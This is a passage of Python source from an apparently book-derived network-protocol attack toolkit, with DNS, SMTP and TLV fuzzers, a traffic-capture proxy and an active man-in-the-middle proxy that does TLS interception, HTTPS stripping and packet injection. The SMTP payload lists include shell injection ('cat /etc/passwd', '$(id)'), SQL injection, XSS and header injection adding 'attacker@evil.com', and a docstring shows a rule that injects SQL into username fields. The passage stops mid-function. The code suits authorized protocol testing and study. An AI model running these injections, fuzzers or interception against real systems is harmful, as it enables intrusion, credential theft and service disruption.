        # 4. Huge QDCOUNT (Ch9: integer overflow in array allocation)
        for qdcount in [0xFFFF, 0x7FFF, 0x1000]:
            hdr = struct.pack(">HHHHHH", 0x1337, 0x0100, qdcount, 0, 0, 0)
            question = self._encode_name("example.com") + struct.pack(">HH", 1, 1)
            fuzz_cases.append((f"qdcount_{qdcount}", hdr + question))

        # 5. Oversized name (max DNS name = 253 chars; overflow test)
        for name_size in [253, 254, 255, 512, 1024]:
            label = "A" * 63
            name = ".".join([label] * (name_size // 64 + 1))
            q = self._build_query(name[:253])
            fuzz_cases.append((f"name_{name_size}", q))

        # 6. EDNS0 buffer size abuse (Ch9: memory exhaustion)
        for buf_size in [0xFFFF, 0x7FFF, 65535]:
            q = self._build_query("example.com")
            edns0 = struct.pack(">BHHIH", 0, 41, buf_size, 0, 0)
            q_with_ar = q[:10]  # up to arcount field
            q_with_ar = struct.pack(">HHHHHH", 0x1337, 0x0100, 1, 0, 0, 1)
            q_with_ar += (self._encode_name("example.com") +
                          struct.pack(">HH", 1, 1) + edns0)
            fuzz_cases.append((f"edns0_{buf_size}", q_with_ar))

        # 7. Completely malformed (random garbage after valid header)
        hdr = struct.pack(">HHHHHH", 0x1337, 0x0100, 1, 0, 0, 0)
        fuzz_cases.append(("garbage_body", hdr + os.urandom(32)))

        logging.info(f"[DNS] Fuzzing {len(fuzz_cases)} cases")
        for i, (label, data) in enumerate(fuzz_cases):
            session.total_cases += 1
            resp = self.send_udp(data)
            if resp is None:
                session.crashes += 1
                logging.warning(f"[DNS] No response to {label}")
                time.sleep(1)
            _print_progress(i + 1, len(fuzz_cases), session)

        return findings


# ── SMTP Module ───────────────────────────────────────────────────────────────

class SMTPModule(ProtocolModule):
    """
    SMTP protocol-aware fuzzer. Text-based like FTP.
    Attack: RCPT TO injection, header injection, attachment overflow,
    command injection in MAIL FROM, EHLO banner overflow.
    """

    def handshake(self, sock: socket.socket) -> bool:
        try:
            sock.settimeout(5.0)
            banner = sock.recv(1024)
            return banner.startswith(b"220")
        except socket.error:
            return False

    def _recv(self, sock: socket.socket) -> bytes:
        try:
            sock.settimeout(3.0)
            return sock.recv(4096)
        except socket.timeout:
            return b""

    def _send(self, sock: socket.socket, cmd: str) -> bytes:
        sock.sendall((cmd + "\r\n").encode())
        return self._recv(sock)

    def base_packets(self) -> list:
        return [
            Packet("SMTP_EHLO",  NulStrField("cmd"), NulStrField("domain")),
            Packet("SMTP_MAIL",  NulStrField("cmd"), NulStrField("from_addr")),
            Packet("SMTP_RCPT",  NulStrField("cmd"), NulStrField("to_addr")),
        ]

    def fuzz_envelope(self, session: "FuzzSession") -> list:
        """Fuzz SMTP envelope commands."""
        findings = []

        ehlo_payloads = [
            "A" * 256, "A" * 4096,
            "%s" * 20, "localhost; cat /etc/passwd",
            "test\r\nDATA\r\nX-Injected: evil\r\n.",
        ]
        from_payloads = [
            "A" * 512 + "@test.com",
            "\">><script>alert(1)</script>\"@test.com",
            "test+${IFS}$(id)@test.com",          # shell injection
            "' OR '1'='1@test.com",               # SQLi
            "admin@test.com\r\nRCPT TO:<attacker@evil.com>",  # header injection
        ]
        rcpt_payloads = [
            "admin@localhost",
            "root@localhost",
            "admin@[127.0.0.1]",
            "A" * 512 + "@test.com",
            "user@test.com>\r\nDATA\r\nX-Header: injected",
        ]

        all_cases = (
            [("EHLO", p) for p in ehlo_payloads] +
            [("MAIL FROM", p) for p in from_payloads] +
            [("RCPT TO",  p) for p in rcpt_payloads]
        )

        for i, (cmd, payload) in enumerate(all_cases):
            s = self._connect()
            if not s:
                continue
            try:
                self._recv(s)   # banner
                self._send(s, "EHLO localhost")
                resp = self._send(s, f"{cmd}:<{payload}>")
                session.total_cases += 1
                if not resp:
                    session.crashes += 1
                    time.sleep(1)
                elif _BASE_AVAILABLE:
                    client = NetClient(self.host, self.port)
                    f = _analyze_response(
                        client, f"{cmd}:{payload}".encode(), resp)
                    if f:
                        findings.append(f)
                        session.findings.append(f)
            except (socket.error, BrokenPipeError):
                session.crashes += 1
            finally:
                try:
                    s.close()
                except Exception:
                    pass
            _print_progress(i + 1, len(all_cases), session)

        return findings


# ── Generic TLV Binary Protocol Module ───────────────────────────────────────

class GenericTLVModule(ProtocolModule):
    """
    Template for custom binary TLV protocols. (Ch3: Tag, Length, Value Pattern)
    Extend this class and override known_tags and message_types to match
    the specific protocol being tested.

    Usage:
      class MyProtoModule(GenericTLVModule):
          KNOWN_TAGS = {0x01: "AUTH", 0x02: "CMD", 0x03: "DATA"}
          MSG_AUTH = Packet("auth",
                            U8("tag", 0x01),
                            U16BE("len"),
                            LenPrefixStrField("username", ">H"),
                            LenPrefixStrField("password", ">H"))
    """

    KNOWN_TAGS: dict = {}  # Override: {tag_byte: "name"}

    def handshake(self, sock: socket.socket) -> bool:
        return True

    def base_packets(self) -> list:
        """
        Generic packets exercising all TLV vulnerability classes.
        Returns packets that cover: unknown tags, length mismatches,
        nested structures, and all boundary values.
        """
        packets = []

        # Generic auth TLV: tag=0x01, LenPrefix username + password
        auth_pkt = Packet(
            "TLV_AUTH",
            U8("tag", 0x01),
            U16BE("total_len", 0),
            LenPrefixStrField("username", ">H", b"admin"),
            LenPrefixStrField("password", ">H", b"admin"),
        )
        packets.append(auth_pkt)

        # Generic command TLV
        cmd_pkt = Packet(
            "TLV_CMD",
            U8("tag", 0x02),
            U16BE("cmd_id", 0x0001),
            LenPrefixStrField("data", ">I", b""),
        )
        packets.append(cmd_pkt)

        # TLV with unknown tag exploration
        for tag in range(0x00, 0x10):
            if tag not in self.KNOWN_TAGS:
                unk_pkt = Packet(
                    f"TLV_UNKNOWN_0x{tag:02X}",
                    U8("tag", tag),
                    U16BE("len", 4),
                    RawField("value", 4, b"AAAA"),
                )
                packets.append(unk_pkt)

        return packets

    def fuzz(self, session: "FuzzSession") -> list:
        return self.fuzz_all(session)


# ─────────────────────────────────────────────────────────────────────────────
# PORT-FORWARD PROXY  (Ch2: Active Network Traffic Capture / Listing 2-4)
# ─────────────────────────────────────────────────────────────────────────────

class PortForwardProxy:
    """
    TCP port-forwarding proxy that captures all traffic as seed files.
    (Ch2: Port-Forwarding Proxy / Figure 2-8)

    Use this to:
      1. Intercept real client-server traffic
      2. Save each packet as a seed file for MutationFuzzer or FieldAwareFuzzer
      3. Understand the protocol structure before writing Packet definitions

    Wire up: client → proxy_port → remote_host:remote_port
    """

    def __init__(self, listen_host: str, listen_port: int,
                 remote_host: str, remote_port: int,
                 seed_dir: str = "/tmp/proto_seeds",
                 capture_cb: Optional[callable] = None):
        self.listen_host = listen_host
        self.listen_port = listen_port
        self.remote_host = remote_host
        self.remote_port = remote_port
        self.seed_dir = Path(seed_dir)
        self.capture_cb = capture_cb  # called with (direction, data) on each packet
        self._stop = threading.Event()
        self._sessions = 0
        self._packets: list = []
        self.seed_dir.mkdir(parents=True, exist_ok=True)

    def _save_seed(self, direction: str, session_id: int,
                   seq: int, data: bytes) -> Path:
        fname = self.seed_dir / f"sess{session_id:04d}_{direction}_{seq:04d}.bin"
        fname.write_bytes(data)
        return fname

    def _handle_connection(self, client_sock: socket.socket,
                           session_id: int) -> None:
        """Bridge client↔server, tee all data to seed files."""
        try:
            remote_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            remote_sock.settimeout(30.0)
            remote_sock.connect((self.remote_host, self.remote_port))
        except (socket.error, ConnectionRefusedError) as e:
            logging.error(f"[Proxy] Cannot connect to {self.remote_host}:{self.remote_port}: {e}")
            client_sock.close()
            return

        seq = [0, 0]  # [client→server seq, server→client seq]

        def forward(src: socket.socket, dst: socket.socket,
                    direction: str, seq_idx: int) -> None:
            try:
                while not self._stop.is_set():
                    src.settimeout(1.0)
                    try:
                        data = src.recv(65535)
                    except socket.timeout:
                        continue
                    if not data:
                        break
                    path = self._save_seed(direction, session_id, seq[seq_idx], data)
                    seq[seq_idx] += 1
                    self._packets.append((direction, data))
                    logging.info(f"[Proxy] {direction} {len(data)}B → {path.name}")
                    if self.capture_cb:
                        self.capture_cb(direction, data)
                    dst.sendall(data)
            except (socket.error, BrokenPipeError):
                pass
            finally:
                try:
                    src.close()
                except Exception:
                    pass
                try:
                    dst.close()
                except Exception:
                    pass

        t1 = threading.Thread(
            target=forward,
            args=(client_sock, remote_sock, "C2S", 0),
            daemon=True
        )
        t2 = threading.Thread(
            target=forward,
            args=(remote_sock, client_sock, "S2C", 1),
            daemon=True
        )
        t1.start()
        t2.start()
        t1.join()
        t2.join()

    def start(self) -> threading.Thread:
        def _accept_loop():
            srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            srv.bind((self.listen_host, self.listen_port))
            srv.listen(10)
            srv.settimeout(1.0)
            logging.info(f"[Proxy] Listening on {self.listen_host}:{self.listen_port} "
                         f"→ {self.remote_host}:{self.remote_port}")
            logging.info(f"[Proxy] Saving seeds to {self.seed_dir}/")
            while not self._stop.is_set():
                try:
                    client, addr = srv.accept()
                    self._sessions += 1
                    sid = self._sessions
                    logging.info(f"[Proxy] Connection {sid} from {addr}")
                    t = threading.Thread(
                        target=self._handle_connection,
                        args=(client, sid),
                        daemon=True
                    )
                    t.start()
                except socket.timeout:
                    continue
                except socket.error:
                    break
            srv.close()

        t = threading.Thread(target=_accept_loop, daemon=True)
        t.start()
        return t

    def stop(self):
        self._stop.set()
        logging.info(f"[Proxy] Stopped. Captured {len(self._packets)} packets "
                     f"across {self._sessions} sessions.")

    def seed_files(self) -> list:
        """Return list of captured C2S seed files (client→server direction)."""
        return sorted(self.seed_dir.glob("*_C2S_*.bin"))

    def load_seeds(self) -> list:
        """Load all captured C2S packets as bytes."""
        return [f.read_bytes() for f in self.seed_files()]


# ─────────────────────────────────────────────────────────────────────────────
# MITM PROXY ENGINE  (Ch2: Active Network Traffic Capture / Figure 2-7)
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class MITMRule:
    """
    A traffic modification rule applied by MITMProxy.

    pattern:     bytes (exact substring match) or compiled re.Pattern (on raw bytes)
    replacement: bytes substitution, or callable(match)->bytes for regex captures
    direction:   "C2S" (client→server only), "S2C" (server→client only), "BOTH"
    label:       human-readable name shown in logs and summary
    enabled:     can be toggled at runtime without removing from the rule list
    hits:        count of times this rule has matched (informational)
    """
    pattern: Union[bytes, "re.Pattern"]
    replacement: Union[bytes, Callable]
    direction: str = "BOTH"
    label: str = ""
    enabled: bool = True
    hits: int = field(default=0, repr=False)


@dataclass
class MITMSession:
    """Per-connection state tracked across the lifetime of one client connection."""
    session_id: int
    client_addr: Tuple
    c2s_log: List[Tuple[float, bytes]] = field(default_factory=list)
    s2c_log: List[Tuple[float, bytes]] = field(default_factory=list)
    start_time: float = field(default_factory=time.time)
    active: bool = True

    def log_packet(self, direction: str, data: bytes) -> None:
        entry = (time.time(), data)
        if direction == "C2S":
            self.c2s_log.append(entry)
        else:
            self.s2c_log.append(entry)

    def save(self, out_dir: Path) -> None:
        """Flush full bidirectional session log to disk as .bin seed files."""
        out_dir.mkdir(parents=True, exist_ok=True)
        for i, (_, data) in enumerate(self.c2s_log):
            (out_dir / f"sess{self.session_id:04d}_C2S_{i:04d}.bin").write_bytes(data)
        for i, (_, data) in enumerate(self.s2c_log):
            (out_dir / f"sess{self.session_id:04d}_S2C_{i:04d}.bin").write_bytes(data)

    @property
    def c2s_bytes(self) -> int:
        return sum(len(d) for _, d in self.c2s_log)

    @property
    def s2c_bytes(self) -> int:
        return sum(len(d) for _, d in self.s2c_log)


class MITMProxy:
    """
    Active MITM TCP proxy with real-time bidirectional traffic modification.
    (Ch2: Active Network Traffic Capture / Figure 2-7)

    Unlike PortForwardProxy (which only captures), MITMProxy reads traffic,
    passes it through a modification pipeline, then forwards the (possibly
    altered) bytes — sitting invisibly between client and server.

    Modification pipeline (applied in this order for every packet):
      1. on_client_data / on_server_data callback  (arbitrary Python code)
      2. Packet template hook                       (parse→field-level change→repack)
      3. Rule engine                                (ordered bytes/regex find-replace)

    Additional capabilities:
      - inject_to_server / inject_to_client         (out-of-band data injection)
      - replay_session                              (re-send a captured session)
      - fuzz_captured_session                       (field-aware fuzz from capture)
      - Optional TLS termination on both sides      (SSL stripping / self-signed cert)

    AUTHORIZED USE ONLY — requires explicit written authorization for the target.
    """

    def __init__(
        self,
        listen_host: str,
        listen_port: int,
        remote_host: str,
        remote_port: int,
        on_client_data: Optional[Callable] = None,
        on_server_data: Optional[Callable] = None,
        tls_client: bool = False,
        tls_server: bool = False,
        tls_certfile: Optional[str] = None,
        tls_keyfile: Optional[str] = None,
        log_dir: str = "/tmp/mitm_log",
        log_traffic: bool = True,
    ):
        self.listen_host = listen_host
        self.listen_port = listen_port
        self.remote_host = remote_host
        self.remote_port = remote_port
        # Hooks: callable(MITMSession, bytes) -> bytes
        self.on_client_data = on_client_data
        self.on_server_data = on_server_data
        self.tls_client = tls_client
        self.tls_server = tls_server
        self.tls_certfile = tls_certfile
        self.tls_keyfile = tls_keyfile
        self.log_dir = Path(log_dir)
        self.log_traffic = log_traffic

        self.rules: List[MITMRule] = []
        self.sessions: Dict[int, MITMSession] = {}
        self._pkt_hooks: Dict[str, Tuple["Packet", Callable]] = {}
        self._active_socks: Dict[int, Tuple[socket.socket, socket.socket]] = {}
        self._stop = threading.Event()
        self._sessions_count = 0
        self._lock = threading.Lock()
        self.log_dir.mkdir(parents=True, exist_ok=True)

    # ── Rule engine ────────────────────────────────────────────────────────────

    def add_rule(
        self,
        pattern: Union[bytes, "re.Pattern"],
        replacement: Union[bytes, Callable],
        direction: str = "BOTH",
        label: str = "",
    ) -> "MITMProxy":
        """
        Add a traffic modification rule.  Returns self for chaining.

        Examples:
          # Downgrade HTTP keep-alive to close
          proxy.add_rule(b"Connection: keep-alive", b"Connection: close",
                         direction="C2S", label="no-keepalive")

          # Strip HTTPS redirect
          proxy.add_rule(re.compile(rb"https://"), b"http://",
                         direction="S2C", label="https-strip")

          # Inject SQL payload into any username field
          proxy.add_rule(b'"username":"', b'"username":"admin\\' OR \\'1\\'=\\'1',
                         direction="C2S", label="sqli-inject")
        """
        self.rules.append(MITMRule(
            pattern=pattern,
            replacement=replacement,
            direction=direction,
            label=label or f"rule_{len(self.rules)}",
        ))
        return self

    def clear_rules(self) -> None:
        self.rules.clear()

    def _apply_rules(self, data: bytes, direction: str) -> bytes:
        for rule in self.rules:
            if not rule.enabled:
                continue
            if rule.direction not in (direction, "BOTH"):
                continue
            if isinstance(rule.pattern, bytes):
                if rule.pattern in data:
                    rule.hits += 1
                    repl = (rule.replacement(data)
                            if callable(rule.replacement) else rule.replacement)
                    data = data.replace(rule.pattern, repl)
                    logging.debug(f"[MITM] Rule '{rule.label}' hit → {direction}")
            else:
                # compiled re.Pattern — operates on bytes
                if rule.pattern.search(data):
                    rule.hits += 1
                    repl = rule.replacement
                    data = rule.pattern.sub(repl, data)
                    logging.debug(f"[MITM] Rule '{rule.label}' regex hit → {direction}")
        return data

    # ── Packet-template hooks ──────────────────────────────────────────────────

    def set_packet_hook(
        self,
        direction: str,
        template: "Packet",
        callback: Callable,
    ) -> None:
        """
        Register a Packet DSL template for structured interception.

        When a packet arrives from `direction` ("C2S" or "S2C"), the raw bytes
        are parsed into a clone of `template`, then `callback(session, packet)`
        is called.  If the callback returns a Packet, it is re-serialized and
        forwarded in place of the original; returning None forwards the original.

        Example — flip an auth flag in every client packet:
          def patch_auth(sess, pkt):
              pkt.set("flags", pkt.get("flags") | 0x01)
              return pkt

          proxy.set_packet_hook("C2S", my_protocol_base_packet, patch_auth)
        """
        self._pkt_hooks[direction] = (template, callback)

    def _apply_packet_hook(
        self, data: bytes, direction: str, session: MITMSession
    ) -> bytes:
        if direction not in self._pkt_hooks:
            return data
        template, cb = self._pkt_hooks[direction]
        try:
            pkt = template.clone()
            pkt.parse(data)
            result = cb(session, pkt)
            if result is not None:
                return result.build()
        except Exception as e:
            logging.debug(f"[MITM] Packet hook ({direction}) error: {e}")
        return data

    # ── TLS helpers ────────────────────────────────────────────────────────────

    @staticmethod
    def generate_self_signed_cert(
        cn: str = "mitm.local",
        out_dir: str = "/tmp/mitm_certs",
    ) -> Tuple[str, str]:
        """
        Generate a self-signed RSA certificate for client-facing TLS termination.
        Returns (certfile_path, keyfile_path).  Requires openssl on PATH.
        AUTHORIZED USE ONLY.
        """
        import subprocess
        out = Path(out_dir)
        out.mkdir(parents=True, exist_ok=True)
        cert = out / "mitm.crt"
        key  = out / "mitm.key"
        if not cert.exists() or not key.exists():
            subprocess.run(
                [
                    "openssl", "req", "-new", "-x509", "-days", "1",
                    "-nodes", "-out", str(cert), "-keyout", str(key),
                    "-subj", f"/CN={cn}",
                ],
                check=True, capture_output=True,
            )
            logging.info(f"[MITM] Generated self-signed cert: {cert}")
        return str(cert), str(key)

    def _wrap_client_tls(self, sock: socket.socket) -> socket.socket:
        """Present our self-signed cert to the connecting client."""
        if not (self.tls_certfile and self.tls_keyfile):
            self.tls_certfile, self.tls_keyfile = self.generate_self_signed_cert()
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(self.tls_certfile, self.tls_keyfile)
        return ctx.wrap_socket(sock, server_side=True)

    def _wrap_server_tls(self, sock: socket.socket) -> socket.socket:
        """Connect to the real server with TLS (cert verification disabled for MITM)."""
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        return ctx.wrap_socket(sock, server_hostname=self.remote_host)

    # ── Traffic injection ──────────────────────────────────────────────────────

    def inject_to_server(self, session_id: int, data: bytes) -> bool:
        """
        Inject arbitrary bytes toward the real server on an active session.
        The data bypasses all hooks and rules — it is sent as-is.
        Returns True if sent successfully.
        """
        with self._lock:
            socks = self._active_socks.get(session_id)
        if not socks:
            logging.warning(f"[MITM] inject_to_server: session {session_id} not active")
            return False
        _, remote = socks
        try:
            remote.sendall(data)
            logging.info(f"[MITM] Injected {len(data)}B → server (sess {session_id})")
            return True
        except socket.error as e:
            logging.error(f"[MITM] inject_to_server: {e}")
            return False

    def inject_to_client(self, session_id: int, data: bytes) -> bool:
        """
        Inject arbitrary bytes toward the client on an active session.
        Returns True if sent successfully.
        """
        with self._lock:
            socks = self._active_socks.get(session_id)
        if not socks:
            logging.warning(f"[MITM] inject_to_client: session {session_id} not active")
            return False
        client, _ = socks
        try:
            client.sendall(data)
            logging.info(f"[MITM] Injected {len(data)}B → client (sess {session_id})")
            return True
        except socket.error as e:
            logging.error(f"[MITM] inject_to_client: {e}")
            return False

    # ── Core modification pipeline ─────────────────────────────────────────────

    def _process(self, data: bytes, direction: str, session: MITMSession) -> bytes:
        """Apply the full modification pipeline to one intercepted chunk."""
        if self.log_traffic:
            session.log_packet(direction, data)

        # Stage 1: user callback
        hook = self.on_client_data if direction == "C2S" else self.on_server_data
        if hook:
            try:
                out = hook(session, data)
                if out is not None:
                    data = out
            except Exception as e:
                logging.error(f"[MITM] hook error ({direction}): {e}")

        # Stage 2: Packet DSL template hook
        data = self._apply_packet_hook(data, direction, session)

        # Stage 3: rule engine
        data = self._apply_rules(data, direction)

        return data

    # ── Connection handler ─────────────────────────────────────────────────────

    def _handle_connection(
        self, client_sock: socket.socket, addr: Tuple, session_id: int
    ) -> None:
        session = MITMSession(session_id=session_id, client_addr=addr)
        with self._lock:
            self.sessions[session_id] = session

        if self.tls_client:
            try:
                client_sock = self._wrap_client_tls(client_sock)
            except ssl.SSLError as e:
                logging.error(f"[MITM] TLS client wrap failed sess{session_id}: {e}")
                client_sock.close()
                return

        try:
            remote_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            remote_sock.settimeout(30.0)
            remote_sock.connect((self.remote_host, self.remote_port))
        except (socket.error, ConnectionRefusedError) as e:
            logging.error(
                f"[MITM] Cannot reach {self.remote_host}:{self.remote_port}: {e}"
            )
            client_sock.close()
            return

        if self.tls_server:
            try:
                remote_sock = self._wrap_server_tls(remote_sock)
            except ssl.SSLError as e:
                logging.error(f"[MITM] TLS server wrap failed sess{session_id}: {e}")
                client_sock.close()
                remote_sock.close()
                return

        with self._lock:
            self._active_socks[session_id] = (client_sock, remote_sock)

        tls_info = ""
        if self.tls_client:
            tls_info += " [TLS↔client]"
        if self.tls_server:
            tls_info += " [TLS↔server]"
        logging.info(
            f"[MITM] Session {session_id}{tls_info}: "
            f"{addr} ↔ {self.remote_host}:{self.remote_port}"
        )

        def _forward(src: socket.socket, dst: socket.socket, direction: str) -> None:
            arrow = "→" if direction == "C2S" else "←"
            try:
                while not self._stop.is_set():
                    src.settimeout(1.0)
                    try:
                        chunk = src.recv(65535)
                    except socket.timeout:
                        continue
                    if not chunk:
                        break
                    modified = self._process(chunk, direction, session)
                    if modified:
                        dst.sendall(modified)
                    delta = len(modified) - len(chunk)
                    tag = f" [Δ{delta:+d}B]" if delta else ""
                    logging.info(
                        f"[MITM] {arrow}{direction} sess{session_id} "
                        f"{len(chunk)}B{tag}"
                    )
            except (socket.error, BrokenPipeError, ssl.SSLError):
                pass
            finally:
                session.active = False
                for s in (src, dst):
                    try:
                        s.close()
                    except Exception:
                        pass

        t_c2s = threading.Thread(
            target=_forward, args=(client_sock, remote_sock, "C2S"), daemon=True
        )
        t_s2c = threading.Thread(
            target=_forward, args=(remote_sock, client_sock, "S2C"), daemon=True
        )
        t_c2s.start()
        t_s2c.start()
        t_c2s.join()
        t_s2c.join()

        with self._lock:
            self._active_socks.pop(session_id, None)

        if self.log_traffic:
            session.save(self.log_dir)
        logging.info(
            f"[MITM] Session {session_id} closed — "
            f"C2S {session.c2s_bytes}B/{len(session.c2s_log)} pkts  "
            f"S2C {session.s2c_bytes}B/{len(session.s2c_log)} pkts"
        )

    # ── Accept loop ────────────────────────────────────────────────────────────

    def start(self) -> threading.Thread:
        """Start the proxy listener in a daemon thread. Returns the thread."""
        def _accept():
            srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            srv.bind((self.listen_host, self.listen_port))
            srv.listen(20)
            srv.settimeout(1.0)
            tls_tag = ""
            if self.tls_client:
                tls_tag += " [TLS↔client]"
            if self.tls_server:
                tls_tag += " [TLS↔server]"
            logging.info(
                f"[MITM] Active{tls_tag}: "
                f"{self.listen_host}:{self.listen_port} "
                f"→ {self.remote_host}:{self.remote_port}  "
                f"logs→{self.log_dir}/"
            )
            while not self._stop.is_set():
                try:
                    client, addr = srv.accept()
                    self._sessions_count += 1
                    sid = self._sessions_count
                    threading.Thread(
                        target=self._handle_connection,
                        args=(client, addr, sid),
                        daemon=True,
                    ).start()
                except socket.timeout:
                    continue
                except socket.error:
                    break
            srv.close()

        t = threading.Thread(target=_accept, daemon=True)
        t.start()
        return t

    def stop(self) -> None:
        self._stop.set()
        total_hits = sum(r.hits for r in self.rules)
        logging.info(
            f"[MITM] Stopped — {self._sessions_count} sessions, "
            f"{len(self.rules)} rules, {total_hits} rule hits"
        )

    # ── Session replay ─────────────────────────────────────────────────────────

    def replay_session(
        self,
        session_id: int,
        target_host: Optional[str] = None,
        target_port: Optional[int] = None,
        delay: float = 0.05,
    ) -> List[Tuple[bytes, bytes]]:
        """
        Replay a captured session's C2S packets toward a target.
        Active rules and hooks are re-applied to each replayed packet.
        Returns list of (sent_bytes, received_response) pairs.

        Useful for:
          - Verifying a bug is reproducible with the exact captured traffic
          - Re-running a session with a modified rule (e.g., injecting a payload)
          - Regression testing after patching the server
        """
        session = self.sessions.get(session_id)
        if not session:
            logging.error(f"[MITM] replay: session {session_id} not found")
            return []

        host = target_host or self.remote_host
        port = target_port or self.remote_port
        results: List[Tuple[bytes, bytes]] = []
        dummy = MITMSession(session_id=0, client_addr=("replay", 0))

        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5.0)
            sock.connect((host, port))
            if self.tls_server:
                sock = self._wrap_server_tls(sock)

            for idx, (_, raw) in enumerate(session.c2s_log):
                modified = self._process(raw, "C2S", dummy)
                sock.sendall(modified)
                time.sleep(delay)
                try:
                    sock.settimeout(2.0)
                    resp = sock.recv(65535)
                except socket.timeout:
                    resp = b""
                results.append((modified, resp))
                logging.info(
                    f"[MITM] Replay sess{session_id} pkt{idx}: "
                    f"sent {len(modified)}B, got {len(resp)}B"
                )
            sock.close()
        except (socket.error, BrokenPipeError, ssl.SSLError) as e:
            logging.error(f"[MITM] Replay error: {e}")

        return results

    # ── Fuzzing integration ────────────────────────────────────────────────────

    def fuzz_captured_session(
        self,
        session_id: int,
        base_packet: "Packet",
        fuzz_session: Optional["FuzzSession"] = None,
        target_host: Optional[str] = None,
        target_port: Optional[int] = None,
    ) -> list:
        """
        Field-aware fuzzing of a captured session's C2S packets. (Ch10 + Ch2)

        For each captured packet:
          1. Parse raw bytes using base_packet as a template
          2. Generate all single-field mutations via Packet.field_mutations()
          3. Send each mutation to the target and record findings

        This bridges passive MITM capture with active field-level fuzzing:
          Capture (MITMProxy) → Parse (Packet DSL) → Mutate → Triage (FuzzSession)
        """
        session = self.sessions.get(session_id)
        if not session:
            logging.error(f"[MITM] fuzz: session {session_id} not found")
            return []

        host = target_host or self.remote_host
        port = target_port or self.remote_port
        findings: list = []
        total_c2s = len(session.c2s_log)

        logging.info(
            f"[MITM] Fuzzing captured session {session_id}: "
            f"{total_c2s} C2S packets"
        )

        for pkt_idx, (_, raw) in enumerate(session.c2s_log):
            try:
                pkt = base_packet.clone()
                pkt.parse(raw)
                mutations = pkt.field_mutations()
                logging.info(
                    f"[MITM] Pkt {pkt_idx}/{total_c2s}: "
                    f"parsed OK → {len(mutations)} mutations"
                )
            except Exception as e:
                logging.debug(f"[MITM] Parse failed for pkt {pkt_idx}: {e}")
                # Fallback: send the raw packet unmodified as a single case
                mutations = [("raw", 0, raw)]

            for field_name, variant, payload in mutations:
                if fuzz_session:
                    fuzz_session.total_cases += 1
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(3.0)
                    sock.connect((host, port))
                    if self.tls_server:
                        sock = self._wrap_server_tls(sock)
                    sock.sendall(payload)
                    try:
                        sock.settimeout(2.0)
                        resp = sock.recv(65535)
                    except socket.timeout:
                        resp = b""
                    sock.close()

                    if _BASE_AVAILABLE and fuzz_session and resp:
                        client = NetClient(host, port)
                        f = _analyze_response(client, payload, resp)
                        if f:
                            f.description = (
                                f"[MITM sess{session_id} pkt{pkt_idx} "
                                f"field={field_name}] " + f.description
                            )
                            findings.append(f)
                            fuzz_session.findings.append(f)
                            logging.warning(f"[MITM] Finding: {f.description[:80]}")
                except (socket.error, BrokenPipeError, ssl.SSLError) as e:
                    if fuzz_session:
                        fuzz_session.crashes += 1
                    logging.warning(
                        f"[MITM] Crash sess{session_id} pkt{pkt_idx} "
                        f"field={field_name}: {e}"
                    )
                    time.sleep(0.5)

        return findings

    def summary(self) -> str:
        lines = [
            f"MITMProxy {self.listen_host}:{self.listen_port} "
            f"→ {self.remote_host}:{self.remote_port}",
            f"  Sessions : {self._sessions_count}",
            f"  Rules    : {len(self.rules)}",
        ]
        for r in self.rules:
            pat = (r.pattern if isinstance(r.pattern, bytes)
                   else r.pattern.pattern)
            lines.append(
                f"    [{r.direction:4s}] '{r.label}' "
                f"pattern={pat[:30]!r}  hits={r.hits}"
            )
        active = sum(1 for s in self.sessions.values() if s.active)
        lines.append(f"  Active   : {active}")
        return "\n".join(lines)


# ─────────────────────────────────────────────────────────────────────────────
# CONVENIENCE: run a full protocol fuzz from CLI
# ─────────────────────────────────────────────────────────────────────────────

def run_http(host: str, port: int, iterations: int = 500,
             vhost: Optional[str] = None) -> None:
    if not _BASE_AVAILABLE:
        print("netproto_exploit_toolkit required")
        return
    session = FuzzSession(target=host, port=port, protocol="HTTP/1.1")
    mod = HTTPModule(host, port, vhost=vhost)
    print(f"[*] HTTP fuzzing {host}:{port}")
    mod.full_fuzz(session)
    _print_summary(session)


def run_dns(host: str, port: int = 53) -> None:
    if not _BASE_AVAILABLE:
        print("netproto_exploit_toolkit required")
        return
    session = FuzzSession(target=host, port=port, protocol="DNS")
    mod = DNSModule(host, port)
    print(f"[*] DNS fuzzing {host}:{port}")
    mod.fuzz(session)
    _print_summary(session)


def run_ftp(host: str, port: int = 21,
            username: str = "anonymous",
            password: str = "anon@") -> None:
    if not _BASE_AVAILABLE:
        print("netproto_exploit_toolkit required")
        return
    session = FuzzSession(target=host, port=port, protocol="FTP")
    mod = FTPModule(host, port)
    print(f"[*] FTP fuzzing {host}:{port}")
    mod.fuzz_commands(username, password, session)
    _print_summary(session)


def run_smtp(host: str, port: int = 25) -> None:
    if not _BASE_AVAILABLE:
        print("netproto_exploit_toolkit required")
        return
    session = FuzzSession(target=host, port=port, protocol="SMTP")
    mod = SMTPModule(host, port)
    print(f"[*] SMTP fuzzing {host}:{port}")
    mod.fuzz_envelope(session)
    _print_summary(session)


def run_proxy(listen_port: int, remote_host: str, remote_port: int,
              seed_dir: str = "/tmp/proto_seeds",
              duration: int = 60) -> None:
    proxy = PortForwardProxy(
        "127.0.0.1", listen_port,
        remote_host, remote_port,
        seed_dir=seed_dir
    )
    t = proxy.start()
    print(f"[*] Proxy up: localhost:{listen_port} → {remote_host}:{remote_port}")
    print(f"[*] Seeds → {seed_dir}/   (running {duration}s, Ctrl-C to stop)")
    try:
        time.sleep(duration)
    except KeyboardInterrupt:
        pass
    finally:
        proxy.stop()
    seeds = proxy.seed_files()
    print(f"[*] Captured {len(seeds)} seed files:")
    for s in seeds[:10]:
        print(f"    {s}")


def run_mitm(
    listen_port: int,
    remote_host: str,
    remote_port: int,
    tls_client: bool = False,
    tls_server: bool = False,
